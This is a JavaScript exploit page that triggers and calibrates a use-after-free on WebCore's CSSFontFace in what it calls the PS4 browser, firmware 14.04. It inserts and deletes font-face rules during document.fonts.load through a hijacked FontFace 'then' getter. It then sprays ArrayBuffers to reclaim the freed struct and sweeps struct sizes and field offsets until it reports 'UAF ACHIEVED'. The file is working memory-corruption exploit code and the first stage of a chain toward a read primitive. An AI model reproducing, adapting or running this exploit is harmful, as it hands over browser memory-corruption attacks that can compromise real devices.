/* cssfontface 14.04 -- UAF reachability probe.

   The chain's first link is a use-after-free on WebCore::CSSFontFace. A style
   rule is inserted, instanced, then deleted while FontFaceSet::load is still
   walking its matchingFaces array with a raw pointer. That pointer is reclaimed
   with ArrayBuffers sized to CSSFontFace, and the struct the engine keeps
   reading is now attacker bytes.

   The read primitive needs five numbers. Four are struct offsets that have not
   moved since 6.00. Two are near the edge: sizeof (0xb8 from 9.00) and m_status
   (0x7a from 10.00). This page measures both on the console, with no kernel
   read and no constants table.

   Memory note: a failed attempt leaves document.fonts.load unsettled, and the
   promise retains the FontFaceSet and the rules it walked. That cannot be
   cancelled from script. One attempt per document, then navigate -- the
   document teardown is the only reliable reset on this browser. */
(function () {
  "use strict";

  var logEl = document.getElementById("log");
  var statusEl = document.getElementById("status");
  var resultsEl = document.getElementById("results");

  var lines = [];

  function log(msg) {
    lines.push(msg);
    if (logEl) {
      logEl.textContent = lines.join("\n");
      logEl.scrollTop = logEl.scrollHeight;
    }
  }

  function say(msg, cls) {
    if (!statusEl) return;
    statusEl.className = cls || "";
    statusEl.textContent = msg;
  }

  function withTimeout(promise, ms, label) {
    return new Promise(function (resolve) {
      var done = false;
      var timer = setTimeout(function () {
        if (!done) {
          done = true;
          resolve({ ok: false, timedOut: true, error: label });
        }
      }, ms);
      promise.then(function (value) {
        if (done) return;
        done = true;
        clearTimeout(timer);
        resolve({ ok: true, value: value });
      }, function (error) {
        if (done) return;
        done = true;
        clearTimeout(timer);
        resolve({ ok: false, error: String(error && error.message ? error.message : error) });
      });
    });
  }

  var Q = new URLSearchParams(location.search);

  function hexArg(name, fallback) {
    var v = Q.get(name);
    if (v === null) return fallback;
    var n = parseInt(v, 16);
    return isNaN(n) ? fallback : n;
  }

  function intArg(name, fallback) {
    var v = Q.get(name);
    if (v === null) return fallback;
    var n = parseInt(v, 10);
    return isNaN(n) ? fallback : n;
  }

  var SPRAY_COUNT = intArg("spray", 0x20);
  var UAF_RULE =
    "@font-face { font-family: b; src: url(nonexistent-font.woff); unicode-range: U+0042; }";

  /* fastMalloc rounds to 16-byte classes, so a struct of 0xbc is reached by an
     ArrayBuffer of either 0xb8 or 0xc0. step 8 across a narrow band is enough.
     CSSFontFace was 0x128 at 6.00 and 0xb8 from 9.00 on, so the band starts
     below 0xb8 and walks up. */
  var SETS = {
    1: [0x90, 0x98, 0xa0, 0xa8, 0xb0, 0xb8, 0xc0, 0xc8, 0xd0],
    2: [0xd8, 0xe0, 0xe8, 0xf0, 0xf8, 0x100, 0x108, 0x110, 0x118],
    3: [0x120, 0x130, 0x140, 0x150, 0x160, 0x180, 0x1a0, 0x200, 0x280]
  };
  var DEFAULT_SIZES = SETS[1];
  var STATUSES = [0x7a, 0x78, 0x80, 0x70, 0x60, 0xa8, 0x120];
  var FAMILIES = ["Helvetica", "Arial", "Sans Serif", "sans-serif", "Times New Roman"];

  var STORE_RUNS = "uaf1404-runs";
  var STORE_NEXT = "uaf1404-next";

  function readRuns() {
    try {
      var raw = localStorage.getItem(STORE_RUNS);
      return raw ? JSON.parse(raw) : {};
    } catch (e) {
      return {};
    }
  }

  function writeRuns(map) {
    try {
      localStorage.setItem(STORE_RUNS, JSON.stringify(map));
    } catch (e) { /* quota or blocked */ }
  }

  function saveRun(report) {
    var map = readRuns();
    var key = "0x" + report.sizeOf.toString(16);
    map[key] = report;
    writeRuns(map);
  }

  function stage0() {
    var caps = [];
    caps.push(["FontFace", typeof FontFace]);
    caps.push(["document.fonts", typeof document.fonts]);
    caps.push(["fonts.load", document.fonts && typeof document.fonts.load]);
    caps.push(["fonts.clear", document.fonts && typeof document.fonts.clear]);
    caps.push(["Uint8Array", typeof Uint8Array]);
    caps.push(["localStorage", typeof localStorage]);
    caps.push(["BigInt", typeof BigInt]);

    try {
      var s = document.createElement("style");
      document.head.appendChild(s);
      s.sheet.insertRule("@font-face { font-family: p; src: local(Arial); }", 0);
      caps.push(["insertRule", "ok, cssRules=" + s.sheet.cssRules.length]);
      caps.push(["cssText", String(s.sheet.cssRules[0].cssText.indexOf("font-face") !== -1)]);
      s.sheet.deleteRule(0);
      document.head.removeChild(s);
    } catch (e) {
      caps.push(["insertRule", "threw: " + e.message]);
    }

    return caps;
  }

  /* A must resolve, or the thenable getter never fires and nothing is freed.
     The reference rule uses local(Helvetica). Ask the engine first. */
  async function probeFamily(family, timeoutMs) {
    var ff = null;
    try {
      ff = new FontFace("probe-" + family.replace(/\W/g, ""), "local(" + family + ")");
      document.fonts.add(ff);
      var r = await withTimeout(document.fonts.load("1em " + ff.family, "A"), timeoutMs, "family");
      var n = r.ok ? r.value.length : 0;
      if (r.ok) r.value.length = 0;
      return { family: family, ok: r.ok && n > 0, count: n, error: r.error || null };
    } catch (e) {
      return { family: family, ok: false, count: 0, error: String(e.message || e) };
    } finally {
      if (ff) {
        try { document.fonts.delete(ff); } catch (e) { /* gone */ }
      }
    }
  }

  async function attempt(sizeOf, statusOff, timeoutMs, family) {
    var t0 = Date.now();
    var abs = new Array(SPRAY_COUNT);
    var fired = false;
    var firedError = null;
    var style = null;
    var A = null;
    var fam = family || "Helvetica";
    var sprayRule = "@font-face { font-family: spray; src: local(" + fam +
      " Bold); unicode-range: U+0043; }";

    var hadThen = Object.prototype.hasOwnProperty.call(FontFace.prototype, "then");
    var oldThen = hadThen ? Object.getOwnPropertyDescriptor(FontFace.prototype, "then") : null;

    try {
      A = new FontFace("a", "local(" + fam + ")", { unicodeRange: "U+0041" });
      document.fonts.add(A);
      void A.loaded;

      style = document.createElement("style");
      document.head.appendChild(style);

      var i;
      for (i = 0; i < SPRAY_COUNT / 4; i++) {
        style.sheet.insertRule(sprayRule, style.sheet.cssRules.length);
      }
      var uafIndex = style.sheet.cssRules.length;
      style.sheet.insertRule(UAF_RULE, style.sheet.cssRules.length);
      for (i = SPRAY_COUNT / 4; i < SPRAY_COUNT; i++) {
        style.sheet.insertRule(sprayRule, style.sheet.cssRules.length);
      }

      void document.body.offsetTop;

      Object.defineProperty(FontFace.prototype, "then", {
        configurable: true,
        get: function () {
          if (this === A && !fired) {
            fired = true;
            try {
              style.sheet.deleteRule(uafIndex);
              void document.body.offsetTop;

              for (var j = style.sheet.cssRules.length - 1; j >= 0; j--) {
                if (style.sheet.cssRules[j].cssText.indexOf("spray") !== -1) {
                  style.sheet.deleteRule(j);
                }
              }
              void document.body.offsetTop;

              for (var k = 0; k < abs.length; k++) {
                var ab = new ArrayBuffer(sizeOf);
                var dv = new DataView(ab);
                dv.setUint32(8, 1, true);
                if (statusOff + 1 <= sizeOf) {
                  dv.setUint8(statusOff, 3);
                }
                abs[k] = ab;
              }
            } catch (e) {
              firedError = String(e && e.message ? e.message : e);
            }
          }
          return undefined;
        }
      });

      var loaded = await withTimeout(document.fonts.load("1em a, b", "AB"), timeoutMs, "fonts.load");

      if (hadThen) {
        try { Object.defineProperty(FontFace.prototype, "then", oldThen); } catch (e) { /* ignore */ }
      } else {
        try { delete FontFace.prototype.then; } catch (e) { /* non-configurable */ }
      }

      var fonts = loaded.ok ? loaded.value : null;
      var report = {
        sizeOf: sizeOf,
        statusOff: statusOff,
        spray: SPRAY_COUNT,
        fired: fired,
        firedError: firedError,
        timedOut: !!loaded.timedOut,
        loadError: loaded.error || null,
        fontCount: fonts ? fonts.length : -1,
        unicodeRanges: [],
        reclaimed: [],
        ms: Date.now() - t0
      };

      if (fonts) {
        for (var fi = 0; fi < fonts.length; fi++) {
          var ur = null;
          try { ur = fonts[fi].unicodeRange; } catch (e) { ur = "<threw>"; }
          report.unicodeRanges.push(String(ur));
        }
      }

      for (var bi = 0; bi < abs.length; bi++) {
        if (!abs[bi]) continue;
        var view = new DataView(abs[bi]);
        var rc = view.getUint32(8, true);
        if (rc !== 1) {
          report.reclaimed.push({ index: bi, refcount: rc });
        }
      }

      if (fonts) {
        try { fonts.length = 0; } catch (e) { /* frozen on some builds */ }
      }

      return report;
    } finally {
      if (A) {
        try { document.fonts.delete(A); } catch (e) { /* gone */ }
      }
      if (style && style.parentNode) {
        style.parentNode.removeChild(style);
      }
      abs.length = 0;
      if (document.fonts && typeof document.fonts.clear === "function") {
        try { document.fonts.clear(); } catch (e) { /* not supported */ }
      }
    }
  }

  function oneLine(r) {
    var s = "sizeof=0x" + r.sizeOf.toString(16) + " status=0x" + r.statusOff.toString(16) +
      " fired=" + r.fired + " fonts=" + r.fontCount;
    if (r.timedOut) s += " TIMEOUT";
    if (r.loadError) s += " ERR";
    if (r.firedError) s += " SPRAYERR";
    s += " rc=" + r.reclaimed.length;
    if (r.reclaimed.length) {
      s += " [" + r.reclaimed.map(function (x) {
        return "#" + x.index + ":" + x.refcount;
      }).join(" ") + "]";
    }
    if (r.unicodeRanges.length) s += " ur=[" + r.unicodeRanges.join(",") + "]";
    s += " " + r.ms + "ms";
    return s;
  }

  function isWin(r) {
    for (var i = 0; i < r.unicodeRanges.length; i++) {
      if (r.unicodeRanges[i] === "U+0-10FFFF") {
        return r.fontCount === 2;
      }
    }
    return false;
  }

  function makeSizes() {
    if (Q.get("wide") !== "1") return DEFAULT_SIZES.slice();
    var from = hexArg("from", 0x80);
    var to = hexArg("to", 0x180);
    var step = hexArg("step", 0x8);
    var out = [];
    for (var s = from; s <= to; s += step) out.push(s);
    return out;
  }

  function urlFor(params) {
    var parts = [];
    for (var i = 0; i < params.length; i++) {
      parts.push(params[i][0] + "=" + params[i][1]);
    }
    return location.pathname + "?" + parts.join("&");
  }

  function baseParams() {
    var p = [["auto", "1"]];
    if (Q.get("wide") === "1") {
      p.push(["wide", "1"]);
      p.push(["from", "0x" + hexArg("from", 0x80).toString(16)]);
      p.push(["to", "0x" + hexArg("to", 0x180).toString(16)]);
      p.push(["step", "0x" + hexArg("step", 0x8).toString(16)]);
    }
    if (Q.get("spray")) p.push(["spray", Q.get("spray")]);
    if (Q.get("stimeout")) p.push(["stimeout", Q.get("stimeout")]);
    return p;
  }

  var ALL = [];

  async function resolveFamily(timeoutMs) {
    log("=== stage 0b: which local families resolve ===");
    var picked = null;
    var forced = Q.get("family");
    var probes = forced ? [forced] : FAMILIES;
    for (var i = 0; i < probes.length; i++) {
      var pr = await probeFamily(probes[i], Math.min(timeoutMs, 1500));
      log("  " + pr.family + ": " +
        (pr.ok ? "resolves, " + pr.count + " face(s)" : "no (" + (pr.error || "0 faces") + ")"));
      if (pr.ok && picked === null) picked = pr.family;
    }
    return picked;
  }

  async function runSingle() {
    var size = hexArg("size", 0xb8);
    var status = hexArg("status", 0x7a);
    var timeoutMs = intArg("timeout", 3000);
    var family = Q.get("family") || null;

    var caps = stage0();
    for (var i = 0; i < caps.length; i++) log("  " + caps[i][0] + ": " + caps[i][1]);
    log("");

    var picked = await resolveFamily(timeoutMs);
    if (picked === null) {
      log("  -> no local family resolved. A cannot load, the getter cannot fire.");
      say("no local font", "bad");
      return;
    }
    if (family) picked = family;
    log("  -> using " + picked);
    log("");

    var r = await attempt(size, status, timeoutMs, picked);
    ALL.push(r);
    saveRun(r);
    log(oneLine(r));
    log("");

    if (isWin(r)) {
      log("=== UAF ACHIEVED ===");
      say("UAF ACHIEVED", "ok");
    } else if (r.reclaimed.length > 0) {
      log("=== reclaim at sizeof=0x" + r.sizeOf.toString(16) + ", status wrong ===");
      say("size 0x" + r.sizeOf.toString(16) + ", status unknown", "run");
    } else {
      log("=== no reclaim at 0x" + r.sizeOf.toString(16) + " ===");
      say("no reclaim", "bad");
    }
  }

  /* one page, a short list, no navigation. the PS4 browser does not hand
     memory back on navigation the way a desktop browser does, so the sweep
     stays small and the spray stays small. */
  async function runSweep(sizes) {
    var status = hexArg("status", 0x7a);
    var timeoutMs = intArg("stimeout", 700);

    var caps = stage0();
    var broken = false;
    for (var i = 0; i < caps.length; i++) {
      log("  " + caps[i][0] + ": " + caps[i][1]);
      if (caps[i][0] === "insertRule" && String(caps[i][1]).indexOf("ok") !== 0) broken = true;
    }
    log("");
    if (broken) {
      log("stylesheet is unusable in this document, stopping.");
      say("stylesheet broken", "bad");
      return;
    }

    var fam = await resolveFamily(timeoutMs);
    if (fam === null) {
      log("  -> no local family resolved.");
      say("no local font", "bad");
      return;
    }
    log("  -> " + fam);
    log("");
    log("=== sweep: " + sizes.length + " sizes, spray=" + SPRAY_COUNT +
      ", status=0x" + status.toString(16) + ", timeout=" + timeoutMs + "ms ===");

    var hit = null;
    for (var s = 0; s < sizes.length; s++) {
      var r = await attempt(sizes[s], status, timeoutMs, fam);
      ALL.push(r);
      saveRun(r);
      log("  " + oneLine(r));
      if (r.reclaimed.length > 0) {
        hit = r;
        log("    ^ reclaim");
        break;
      }
    }

    if (hit === null) {
      log("");
      log("=== no reclaim in this set ===");
      say("no reclaim in this set", "bad");
      return;
    }

    log("");
    log("=== size pinned at 0x" + hit.sizeOf.toString(16) + ", sweeping m_status ===");
    var win = null;
    for (var st = 0; st < STATUSES.length; st++) {
      var r2 = await attempt(hit.sizeOf, STATUSES[st], Math.max(timeoutMs, 1500), fam);
      ALL.push(r2);
      saveRun(r2);
      log("  " + oneLine(r2));
      if (isWin(r2)) {
        win = r2;
        break;
      }
    }

    log("");
    if (win !== null) {
      log("=== UAF ACHIEVED ON THIS BUILD ===");
      log("  sizeof   = 0x" + win.sizeOf.toString(16));
      log("  m_status = 0x" + win.statusOff.toString(16));
      say("UAF ACHIEVED", "ok");
    } else {
      log("=== size 0x" + hit.sizeOf.toString(16) + " reclaims, status not found ===");
      log("    next: ?size=0x" + hit.sizeOf.toString(16) + "&status=<candidate>&auto=1");
      say("size 0x" + hit.sizeOf.toString(16), "run");
    }
  }

  function finish() {
    var map = readRuns();
    var keys = Object.keys(map);
    log("=== stored runs: " + keys.length + " ===");
    for (var i = 0; i < keys.length; i++) {
      log("  " + oneLine(map[keys[i]]));
    }
    if (resultsEl) {
      resultsEl.textContent = keys.map(function (k) { return oneLine(map[k]); }).join("\n");
    }
    say(keys.length + " runs stored", "");
  }

  function boot() {
    var mode = Q.get("mode");
    var go = Q.get("go");

    if (Q.get("report") === "1" || mode === "report") {
      say("report", "");
      finish();
      return;
    }

    if (go !== null && Object.prototype.hasOwnProperty.call(SETS, go)) {
      say("sweeping", "run");
      runSweep(SETS[go]);
      return;
    }

    if (Q.get("auto") === "1") {
      say("running", "run");
      if (mode === "sweep") {
        runSweep(makeSizes());
      } else {
        runSingle();
      }
      return;
    }

    say("idle", "");
    log("press a start button, or use a link above.");
  }

  window.uaf1404 = {
    run: function () {
      lines.length = 0;
      say("running", "run");
      runSingle();
    },
    attempt: attempt,
    dump: function () { return ALL; },
    runs: readRuns
  };

  boot();
})();
